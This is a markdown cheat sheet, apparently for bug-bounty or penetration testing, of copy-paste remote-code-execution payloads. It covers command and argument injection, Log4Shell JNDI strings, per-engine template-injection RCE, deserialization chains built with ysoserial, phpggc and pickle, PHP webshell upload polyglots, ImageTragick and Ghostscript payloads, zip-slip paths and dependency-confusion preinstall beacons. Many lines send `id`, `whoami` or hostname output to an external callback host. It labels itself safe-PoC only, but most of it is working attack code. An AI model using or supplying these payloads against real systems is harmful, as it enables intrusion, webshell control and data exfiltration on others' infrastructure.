# Master RCE Payload Library

> Copy-paste ready, tiered probes → exploitation. Replace `CB.oast.fun` with your Burp Collaborator /
> interactsh subdomain (unique per parameter for attribution). **Safe-PoC only**: `id`/`whoami`/`hostname`/
> `sleep`/canary-read — never destructive.

---

## TIER 0 — UNIVERSAL DETECTION POLYGLOTS (fire first, fast)

```
;id
| id
`id`
$(id)
%0aid
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
${{<%[%'"}}%\.
${jndi:ldap://CB.oast.fun/x}
'+`id`+'
"|"id"|"
```

---

## TIER 1 — COMMAND INJECTION (separators / blind / OOB)

```bash
# Separators (sh):
;id            | id           || id          & id          && id          `id`          $(id)
%0aid          %0d%0aid       \nid           ${IFS}id

# In already-quoted contexts:
"; id; "       '; id; '       "|id|"        ')||id||('

# Blind timing:
;sleep 10      & ping -c 10 127.0.0.1 &     && timeout 10     %0asleep%2010

# OOB exfil (Linux):
;nslookup `whoami`.CB.oast.fun
;curl http://CB.oast.fun/$(id|base64)
;wget -qO- http://CB.oast.fun/$(hostname)
$(curl http://CB.oast.fun/`whoami`)
;X=$(id|base64|tr -d '=');nslookup $X.CB.oast.fun

# OOB exfil (Windows):
& nslookup %USERNAME%.CB.oast.fun &
& certutil -urlcache -split -f http://CB.oast.fun/ x &
| for /f %i in ('whoami') do nslookup %i.CB.oast.fun

# Canary read:
;curl http://CB.oast.fun/$(cat /etc/hostname)

# Filter bypass (spaces / keywords):
{cat,/etc/hostname}     cat$IFS/etc/hostname     cat</etc/hostname
i''d     c"a"t     w'h'oami     $(printf "\151\144")     echo aWQ=|base64 -d|sh
```

## TIER 1b — ARGUMENT / FLAG INJECTION (no shell metachars)

```
tar    --use-compress-program=id            -I'sh -c id'
curl   --config /etc/passwd                 -o /var/www/html/shell.php
wget   --use-askpass=id                     --output-document=/path
git    --upload-pack='sh -c "curl http://CB.oast.fun/`id`"'
       -c core.fsmonitor='sh -c id'         ext::sh -c id
ssh    -oProxyCommand='id'
find   . -exec id {} ;
# Probe acceptance: target=--help  /  file=-v   (tool prints help/version → flag reached argv)
```

## TIER 1c — LOG4SHELL / JNDI

```
${jndi:ldap://CB.oast.fun/x}
${jndi:dns://CB.oast.fun/x}
${jndi:rmi://CB.oast.fun/x}
${${::-j}${::-n}${::-d}${::-i}:ldap://CB.oast.fun/x}
${${lower:j}ndi:${lower:l}dap://CB.oast.fun/x}
# Inject into: User-Agent, X-Forwarded-For, Referer, Authorization, username, search
```

---

## TIER 2 — SSTI (per engine)

```
# Detection ladder:
{{7*7}}        {{7*'7'}}        ${7*7}        #{7*7}        <%= 7*7 %>        @(7*7)        {7*7}        %{7*7}

# Jinja2 (Python) — {{7*'7'}}==7777:
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://CB.oast.fun/`id`').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}

# Twig (PHP) — {{7*'7'}}==49:
{{ ['id'] | filter('system') }}
{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('curl http://CB.oast.fun/`id`') }}

# Freemarker (Java):
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("curl http://CB.oast.fun/`id`") }

# Velocity (Java):
#set($e=$x.class.forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null))$e.exec("id")

# Thymeleaf / SpEL / OGNL:
__${T(java.lang.Runtime).getRuntime().exec('curl http://CB.oast.fun/x')}__::.x
%{(#a=@java.lang.Runtime@getRuntime().exec('id'))}

# Smarty (PHP):
{system('id')}        {php}system('id');{/php}

# ERB (Ruby):
<%= `id` %>           <%= system('curl http://CB.oast.fun/`id`') %>

# EJS / Pug / Nunjucks (JS):
<%= global.process.mainModule.require('child_process').execSync('id') %>
#{global.process.mainModule.require('child_process').execSync('id')}
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}

# Mako (Python):
${ __import__('os').popen('id').read() }

# Razor (.NET):
@{ System.Diagnostics.Process.Start("cmd","/c nslookup %COMPUTERNAME%.CB.oast.fun"); }
```

---

## TIER 3 — DESERIALIZATION (magic bytes + chains)

```
# Magic-byte / marker fingerprints:
Java:    AC ED 00 05  →  rO0AB...
.NET:    AAEAAAD/////   |   JSON "$type":   |   __VIEWSTATE=
PHP:     O:8:"Class":N:{...}   |   a:2:{...}
Python:  \x80\x04 / \x80\x02  →  gASV / gAJ...
Ruby:    \x04\x08  →  BAh...
YAML:    !!python/object   |   !!ruby/object
Node:    {"rce":"_$$ND_FUNC$$_function(){...}()"}
```
```bash
# Reachability FIRST (Java, no gadget needed):
java -jar ysoserial.jar URLDNS 'http://CB.oast.fun/probe' | base64 -w0

# Java RCE chains (match classpath):
java -jar ysoserial.jar CommonsCollections6 'curl http://CB.oast.fun/`id`' | base64 -w0
java -jar ysoserial.jar Spring1 'nslookup `hostname`.CB.oast.fun' | base64 -w0

# PHP (phpggc):
phpggc Monolog/RCE1 system 'curl http://CB.oast.fun/`id`'
phpggc -p phar -o evil.phar Monolog/RCE1 system 'id'
# Hand-rolled object injection:
O:8:"ClassName":1:{s:3:"cmd";s:2:"id";}

# Python pickle:
python3 -c 'import pickle,os,base64;print(base64.b64encode(pickle.dumps(type("x",(),{"__reduce__":lambda s:(os.system,("nslookup `whoami`.CB.oast.fun",))})())).decode())'

# PyYAML:
!!python/object/apply:os.system ["curl http://CB.oast.fun/`id`"]
!!python/object/apply:subprocess.check_output [["id"]]

# .NET (ysoserial.net):
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "nslookup %COMPUTERNAME%.CB.oast.fun"
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "id"
# Json.NET probe: {"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework", ...}

# Node (node-serialize):
{"rce":"_$$ND_FUNC$$_function (){require('child_process').exec('nslookup `hostname`.CB.oast.fun')}()"}
```

---

## TIER 4 — MALICIOUS FILE UPLOAD (polyglots / parser triggers)

```
# Webshell extensions to try:
shell.php  shell.phtml  shell.php5  shell.phar  shell.pht  shell.pHp  shell.php.jpg  shell.php%00.jpg
shell.php;.jpg  shell.aspx  shell.jsp  shell.jspx  .htaccess(AddType x-httpd-php .jpg)

# Magic-byte polyglot body (passes getimagesize/sniff):
GIF89a;<?php system($_GET['c']); ?>

# Minimal read-only proof shell:
<?php echo shell_exec('id'); ?>

# ImageMagick / ImageTragick .mvg (CVE-2016-3714):
push graphics-context
viewbox 0 0 640 480
fill 'url(https://x/"|curl http://CB.oast.fun/$(id|base64))'
pop graphics-context

# Ghostscript EPS/PS (%pipe% sandbox escape):
%!PS
{ ( %pipe%curl http://CB.oast.fun/`id` ) (w) file } ...

# ffmpeg m3u8 file-read (escalate from):
#EXTM3U
#EXTINF:1.0
file:///etc/passwd

# SVG XXE (file read):
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>

# ExifTool CVE-2021-22204 — crafted DjVu metadata (use public PoC generator); triggered by "strip metadata".

# Zip-slip entry names:
../../../../var/www/html/shell.php
..\..\..\windows\temp\evil.bat
```

---

## TIER 5 — DEPENDENCY CONFUSION (CI/CD supply chain)

```bash
# 1. Mine internal names (package.json / requirements.txt / Gemfile / pom.xml / composer.json / JS bundles)
# 2. Check claimable on public registry:
npm view <name>            # 404 = claimable
pip index versions <name>
gem list -r <name>
# 3. SAFE beacon-only package (version higher than internal):
#    npm package.json:
#      "scripts": { "preinstall": "node -e \"require('dns').lookup(require('os').hostname()+'.CB.oast.fun',()=>{})\"" }
#    Python setup.py:
#      import subprocess,socket; subprocess.call(['nslookup', socket.gethostname()+'.CB.oast.fun'])
npm publish
# 4. Callback from INTERNAL hostname at CB = build infra executed your code.
```

---

## TIER 6 — EXPOSED INFRA (unauth RCE surfaces to probe)

```
Jenkins        /script  /scriptText  /computer/(master)/script   (Groovy console → exec)
Kubernetes     :6443 :10250 (kubelet /run /exec)  open API → deploy pod → cluster RCE (Snapchat $25k)
Argo CD        unauth UI/API → sync malicious app
Grafana        /api/datasources/proxy  (SSRF→); plugin CVEs
Airflow        /admin → DAG with BashOperator
Spring Actuator /actuator/env  /actuator/jolokia  /actuator/gateway  → set props / JNDI → RCE
Consul / Nomad  job submit → exec
Docker API     :2375 unauth → run container w/ host mount
```

---

## OOB PROOF SNIPPETS (the evidence layer)

```bash
# Start a listener (interactsh):  interactsh-client -v
# Or use Burp Collaborator (mcp__burp__*). One subdomain per parameter.
# A callback carrying command OUTPUT (uid=33(www-data)...) attributable to your unique token
# = unambiguous arbitrary execution. A bare hit may be SSRF — always exfil `id`/`hostname`.
```
